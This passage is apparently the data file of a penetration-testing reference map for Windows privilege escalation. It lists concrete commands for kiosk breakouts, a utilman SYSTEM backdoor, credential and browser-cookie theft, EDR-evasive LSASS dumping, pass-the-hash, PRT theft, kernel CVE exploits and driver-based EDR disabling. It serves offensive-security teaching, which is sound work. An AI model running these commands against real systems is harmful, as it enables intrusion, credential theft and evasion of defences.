          cmds: ["msconfig            # Tools tab -> Command Prompt -> Launch (High-IL child)", "azman.msc           # Help -> Help Topics -> file dialog -> cmd.exe"],
          outcomes: [{ label: "high integrity", color: "#4ade80" }],
          moveTo: [{ section: "gui-interactive", note: "more interactive/kiosk breakouts" }, { section: "system", note: "elevated routes open up" }] }
      ]
    },
    {
      id: "gui-interactive", title: "GUI / Kiosk / Interactive Escalation", color: "#a78bfa", tag: "interactive",
      desc: "On a console, RDP, kiosk or Citrix/RDS session, a graphical surface that already runs higher can be walked into a shell. A child process inherits its parent's token — make a High/SYSTEM GUI launch anything and that thing runs at the parent's level.",
      techniques: [
        { id: "gui-system", title: "Break out of a GUI running as SYSTEM/admin",
          theory: { label: "Windows Local Privilege Escalation", url: "theory/2026-10-15-windows-local-privilege-escalation.html" },
          vuln: { label: "UAC Bypass (GUI methods)", url: "vuln-detail.html?vuln=uac-bypass" },
          desc: "Vendor updaters, installers, 'repair' wizards and setup UIs often sit on the interactive desktop as SYSTEM. Use their Open / Save As / Browse / Print / Help dialog to spawn a child — type cmd.exe in the filename/address box, or right-click an .exe -> Open.",
          cmds: ["# in any File dialog of the elevated app, filename/address box:", "cmd.exe", "%windir%\\system32\\cmd.exe"],
          outcomes: [{ label: "SYSTEM", color: "#4ade80" }],
          moveTo: [{ section: "system", note: "child inherits SYSTEM/admin" }] },
        { id: "accessibility", title: "Accessibility SYSTEM shell (sethc / utilman)",
          theory: { label: "Windows Persistence", url: "theory/2026-10-09-windows-persistence.html" },
          desc: "Replace or IFEO-hijack sethc.exe (Shift x5) or utilman.exe (Win+U) with cmd.exe — then at the logon/lock screen the shell runs as SYSTEM, before any login. Needs the write (SeRestore/SeTakeOwnership or offline access).",
          cmds: ["# with write to System32 (e.g. via SeBackup/SeRestore or offline):", "copy /y C:\\Windows\\System32\\cmd.exe C:\\Windows\\System32\\utilman.exe", "# then Win+U at the lock screen -> nt authority\\system"],
          outcomes: [{ label: "SYSTEM", color: "#4ade80" }],
          moveTo: [{ section: "system", note: "SYSTEM shell at the logon screen" }] },
        { id: "kiosk", title: "Kiosk / Citrix / RDS published-app breakout",
          theory: { label: "Windows Local Privilege Escalation", url: "theory/2026-10-15-windows-local-privilege-escalation.html" },
          desc: "Break out of the one allowed app through common dialogs, hyperlinks, an embedded browser, or a Save-As address bar to reach Explorer/cmd on the host, then enumerate like any foothold. Classic on locked-down terminals and Citrix/RDS farms.",
          cmds: ["# Print -> 'Find a printer' / 'Print to file'; Help -> 'Jump to URL' into a browser;", "# a Save-As dialog address bar -> type cmd.exe ; right-click -> 'Open file location'"],
          outcomes: [{ label: "Shell on the host", color: "#94a3b8" }],
          moveTo: [{ section: "foothold", note: "now enumerate the host for SYSTEM" }] }
      ]
    },
    {
      id: "stored-creds", title: "Stored Credentials & Secrets", color: "#a78bfa", tag: "loot",
      desc: "Hosts accumulate secrets that skip escalation entirely by handing you a higher-privileged account — and, once you are admin, the local secret stores give you the rest.",
      techniques: [
        { id: "files-reg", title: "Unattend / GPP / registry / cmdkey",
          theory: { label: "Windows Credential Storage", url: "theory/2026-08-18-windows-credential-storage.html" },
          vuln: { label: "GPP cpassword", url: "vuln-detail.html?vuln=gpp-passwords" },
          desc: "Answer files, Group Policy Preferences cpassword, Winlogon autologon, saved RDP / Credential Manager entries, config files and scripts.",
          cmds: ["findstr /spin \"password\" C:\\*.xml C:\\*.ini C:\\*.config 2>nul", "reg query \"HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\"", "cmdkey /list"],
          outcomes: [{ label: "admin creds", color: "#f59e0b" }],
          moveTo: [{ section: "system", note: "reuse the recovered account" }] },
        { id: "credman-dpapi", title: "Credential Manager & DPAPI",
          theory: { label: "Windows Credential Storage", url: "theory/2026-08-18-windows-credential-storage.html" },
          vuln: { label: "DPAPI Abuse", url: "vuln-detail.html?vuln=dpapi-abuse" },
          desc: "The Windows Vault and DPAPI-protected blobs (saved logins, RDP, Wi-Fi, app secrets) decrypt with the user's masterkey — or, as SYSTEM, with the DPAPI backup key.",
          cmds: ["vaultcmd /listcreds:\"Windows Credentials\" /all", "# SharpDPAPI / mimikatz dpapi:: to decrypt masterkeys + blobs"],
          outcomes: [{ label: "credentials", color: "#f59e0b" }],
          moveTo: [{ section: "system", note: "reuse decrypted credentials" }] },
        { id: "browser", title: "Browser passwords, cookies & sessions",
          theory: { label: "Browser Credential & Token Theft", url: "theory/2026-10-15-browser-credential-theft.html" },
          desc: "Chrome/Edge/Firefox profiles hold saved logins, cookies and live session tokens. In the MFA era a stolen session cookie — imported into your browser to ride the already-authenticated session — is often worth more than a password. Recent Chromium wraps cookies in App-Bound Encryption, so the old DPAPI-only decrypt no longer covers them.",
          cmds: ["# Chromium: %LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\{Login Data, Network\\Cookies}", "# Firefox: key4.db + logins.json -> firefox_decrypt"],
          branches: [
            { label: "Passwords — DPAPI (still works)", note: "Login Data stays AES-GCM under a DPAPI-wrapped key; App-Bound Encryption only changed cookie storage. Decrypt with SharpChrome or the user's masterkey.", cmds: ["SharpChrome logins /unprotect"], outcomes: [{ label: "saved passwords", color: "#f59e0b" }] },
            { label: "Cookies — defeat App-Bound Encryption", note: "Chrome 127+ (Jul 2024) encrypts cookies via a SYSTEM elevation (COM) service that path-checks the caller. Bypass by calling it from Chrome's own directory or injecting a Chrome process, or the no-admin COM-hijack that forces a DPAPI downgrade (CyberArk 'C4 Bomb'; its padding-oracle variant cracks ABE directly). Public tooling: Chrome-App-Bound-Encryption-Decryption (adopted by Lumma/Stealc/Vidar).", cmds: ["# elevation-service abuse -> plaintext cookies", "# import cookies into your browser -> ride the live session (MFA already satisfied)"], outcomes: [{ label: "session cookies", color: "#4ade80" }] }
          ],
          outcomes: [{ label: "credentials / sessions", color: "#f59e0b" }],
          moveTo: [{ section: "system", note: "reuse creds / ride live sessions" }] },
        { id: "sam-lsa", title: "SAM + SYSTEM / LSA secrets (admin)",
          theory: { label: "Windows Credential Storage", url: "theory/2026-08-18-windows-credential-storage.html" },
          vuln: { label: "SAM & LSA Secrets", url: "vuln-detail.html?vuln=sam-lsa-secrets" },
          desc: "With admin, dump the local SAM for account hashes and LSA secrets for service-account passwords / cached domain logons. A reused local-admin hash pass-the-hashes the whole fleet.",
          cmds: ["reg save hklm\\sam sam.hive & reg save hklm\\system system.hive", "impacket-secretsdump -sam sam.hive -system system.hive LOCAL", "netexec smb 10.10.10.0/24 -u administrator -H <nthash> --local-auth"],
          outcomes: [{ label: "admin hashes", color: "#f59e0b" }],
          moveTo: [{ section: "system", note: "pass-the-hash onward" }] },
        { id: "lsass", title: "Dump LSASS (admin / SeDebug)",
          theory: { label: "LSASS Dumping & Credential Extraction", url: "theory/2026-10-09-lsass-credential-extraction.html" },
          vuln: { label: "LSASS Dumping", url: "vuln-detail.html?vuln=lsass-dumping" },
          desc: "LSASS can hold NT hashes, Kerberos keys/tickets and (WDigest/legacy only) cleartext. Two modern realities decide what you actually get: the classic comsvcs MiniDump is signatured and caught by every EDR, and Credential Guard (default-on since Win11 22H2 / Server 2022 Enterprise) seals those secrets in VBS. Pick the method and your expectations from the branches.",
          cmds: ["tasklist /fi \"imagename eq lsass.exe\"   # find the pid", "# choose an evasive dump below, then parse the .dmp offline on Kali"],
          branches: [
            { label: "Evasive dump (comsvcs is caught)", note: "EDR flags rundll32 comsvcs MiniDump and a direct OpenProcess on lsass. Prefer a handle-duplication / direct-syscall dumper (nanodump), a PssCaptureSnapshot clone, or a signed-LOLBin dump, then exfil and parse offline.", cmds: ["nanodump.x64.exe --fork -w C:\\temp\\l.dmp", "pypykatz lsa minidump C:\\temp\\l.dmp   # parse off-host"], outcomes: [{ label: "dump captured", color: "#f59e0b" }] },
            { label: "Credential Guard on — the dump yields little", note: "Default-on Win11 22H2+/Server 2022 Enterprise keeps LSA secrets in LSAIso (VBS): no NTLM/TGT keys, no cleartext. Pivot to what CG does NOT cover — DPAPI, tickets you can still request as the user, and the cloud PRT.", cmds: ["Get-ComputerInfo | Select *DeviceGuard*   # VBS / CG state", "# then: DPAPI blobs, Rubeus tickets, sekurlsa::cloudap (PRT)"], outcomes: [{ label: "go DPAPI / tickets / PRT", color: "#a78bfa" }] },
            { label: "Classic parse (CG off / legacy)", note: "Where Credential Guard is absent (Pro edition, older builds, Server pre-2022) the dump still yields hashes, Kerberos keys and sometimes cleartext.", cmds: ["# mimikatz: sekurlsa::minidump l.dmp -> sekurlsa::logonpasswords / ekeys"], outcomes: [{ label: "hashes / tickets / cleartext", color: "#f59e0b" }] }
          ],
          outcomes: [{ label: "domain creds / tickets", color: "#f59e0b" }],
          moveTo: [{ section: "system", note: "reuse creds / tickets to pivot" }] },
        { id: "prt-cloud", title: "Cloud PRT & session-token theft (Entra-joined)",
          theory: { label: "AiTM, Token & Session Theft", url: "theory/2026-10-15-aitm-token-and-session-theft.html" },
          desc: "On an Entra-joined / hybrid host the Primary Refresh Token is the keys to the tenant — replay it for SSO as the user with MFA already satisfied, no password needed. On a modern corporate laptop this usually beats any on-host hash, and Credential Guard does not protect it.",
          cmds: ["dsregcmd /status   # AzureAdJoined / DomainJoined? AzureAdPrt : YES?", "# as SYSTEM: mimikatz sekurlsa::cloudap   — or ROADtoken / roadtx for a usable PRT cookie", "# AADInternals: Get-AADIntUserPRTToken"],
          outcomes: [{ label: "cloud SSO as user", color: "#4ade80" }, { label: "MFA bypassed", color: "#f59e0b" }],
          moveTo: [{ section: "system", note: "pivot into the tenant with the PRT" }] }
      ]
    },
    {
      id: "kernel", title: "Kernel, Driver & CVE Exploits", color: "#3b9ee5", tag: "CVE",
      desc: "When the host is behind on patches, a local-SYSTEM exploit may be a shortcut — but match the build and hotfixes carefully and weigh the stability/OPSEC cost before firing one.",
      techniques: [
        { id: "cve", title: "Patch-level / fast-path CVEs",
          theory: { label: "Fast-Path CVEs", url: "theory/2026-09-24-fast-path-cves.html" },
          vuln: { label: "PrintNightmare", url: "vuln-detail.html?vuln=printnightmare" },
          desc: "Compare the OS build and missing hotfixes to known local-SYSTEM CVEs; verify applicability before running. The branches are the usual high-value ones.",
          cmds: ["systeminfo", "wmic qfe get HotFixID,InstalledOn", "# map build + hotfixes to a known local-SYSTEM CVE (e.g. WES-NG / winPEAS)"],
          branches: [
            { label: "PrintNightmare — Print Spooler driver install", cve: "CVE-2021-34527", note: "Authenticated user installs a malicious printer driver and runs code as SYSTEM (also the RCE CVE-2021-1675). Needs the Spooler running.", cmds: ["Invoke-Nightmare   # or the SharpPrintNightmare / CVE-2021-1675 PoC"], outcomes: [{ label: "SYSTEM", color: "#4ade80" }] },
            { label: "HiveNightmare / SeriousSAM — world-readable hives", cve: "CVE-2021-36934", note: "Overly permissive ACLs on the SAM/SYSTEM/SECURITY hives let a non-admin read them from a VSS shadow copy and extract the local admin hash. Win10/11 1809+.", cmds: ["# read \\\\?\\GLOBALROOT\\Device\\HarddiskVolumeShadowCopyN\\Windows\\System32\\config\\SAM", "impacket-secretsdump -sam SAM -system SYSTEM LOCAL"], outcomes: [{ label: "admin hash", color: "#f59e0b" }] },
            { label: "CLFS driver EoP (exploited in the wild)", cve: "CVE-2025-29824", note: "A clfs.sys use-after-free giving standard-user -> SYSTEM, run in the wild by Storm-2460 (PipeMagic) to stage ransomware; patched Apr 2025, Win11 24H2 hardened against it. CLFS is a recurring EoP class (also CVE-2023-28252, CVE-2024-49138) — match the patch level.", outcomes: [{ label: "SYSTEM", color: "#4ade80" }] },
            { label: "afd.sys WinSock EoP — reliable public PoC", cve: "CVE-2023-21768", note: "An arbitrary kernel write in the Ancillary Function Driver (AfdNotifyRemoveIoCompletion), weaponised to SYSTEM via I/O-ring primitives. Very reliable public PoC + Metasploit module on Win11 22H2 / Server 2022 up to the Jan-2023 patch.", cmds: ["# msf exploit/windows/local/cve_2023_21768_afd_lpe"], outcomes: [{ label: "SYSTEM", color: "#4ade80" }] },
            { label: "Win32k EoP", cve: "CVE-2022-21882", note: "Win32k use-after-free (bypass of the CVE-2021-1732 fix) for kernel-level SYSTEM on unpatched Win10/Server builds.", outcomes: [{ label: "SYSTEM", color: "#4ade80" }] },
            { label: "Windows Installer repair/rollback EoP", cve: "CVE-2025-27727", note: "A recent Windows Installer cleanup/arbitrary-path flaw abused for SYSTEM — representative of the recurring msiexec rollback LPE class; verify the patch level.", outcomes: [{ label: "SYSTEM", color: "#4ade80" }] }
          ],
          outcomes: [{ label: "SYSTEM", color: "#4ade80" }],
          moveTo: [{ section: "system", note: "the exploit yields SYSTEM" }] },
        { id: "byovd", title: "Bring Your Own Vulnerable Driver (BYOVD)",
          theory: { label: "Process Injection — Concepts & Detection", url: "theory/2026-10-15-process-injection-and-loaders.html" },
          desc: "Load a known-vulnerable but signed driver (needs admin/SeLoadDriver) and use its arbitrary read/write primitive for kernel code execution — also the standard way to disable EDR callbacks.",
          cmds: ["# load the signed vulnerable .sys, then use its IOCTL read/write primitive", "# e.g. loldrivers.io catalogues candidate drivers"],
          outcomes: [{ label: "Kernel / SYSTEM", color: "#4ade80" }, { label: "EDR blinded", color: "#f59e0b" }],
          moveTo: [{ section: "system", note: "kernel code execution" }] }
      ]
    },
    {
      id: "system", title: "SYSTEM / Local Admin", color: "#4ade80", tag: "You own it",
      desc: "You hold SYSTEM or local admin. Loot credentials, establish durable access, and pivot into the domain.",
      techniques: [
        { id: "post", title: "Dump credentials & pivot to the domain",
          theory: { label: "LSASS Dumping & Credential Extraction", url: "theory/2026-10-09-lsass-credential-extraction.html" },
          vuln: { label: "AD Attack Map", url: "ad-map.html" },
          desc: "Harvest LSASS, the SAM, LSA secrets and cached logons, then move into the domain (pass-the-hash, pass-the-ticket, DCSync) — the AD map takes it from here.",
          cmds: ["# dump LSASS + SAM, then feed creds/tickets into the AD attack path"],
          outcomes: [{ label: "domain pivot", color: "#4ade80" }],
          moveTo: [{ section: "stored-creds", note: "harvest every local secret store" }] },
        { id: "persist", title: "Establish persistence",
          theory: { label: "Windows Persistence", url: "theory/2026-10-09-windows-persistence.html" },
          desc: "Plant durable access scaled to the engagement — a service/task, a Run key, a WMI event subscription, or an accessibility/shortcut backdoor — and document it for clean-up.",
          cmds: ["# choose reliability vs. noise; log every change for the report and rollback"],
          outcomes: [{ label: "Durable access", color: "#4ade80" }],
          moveTo: [{ section: "stored-creds", note: "reuse harvested creds across the estate" }] }
      ]
    }
  ]
};
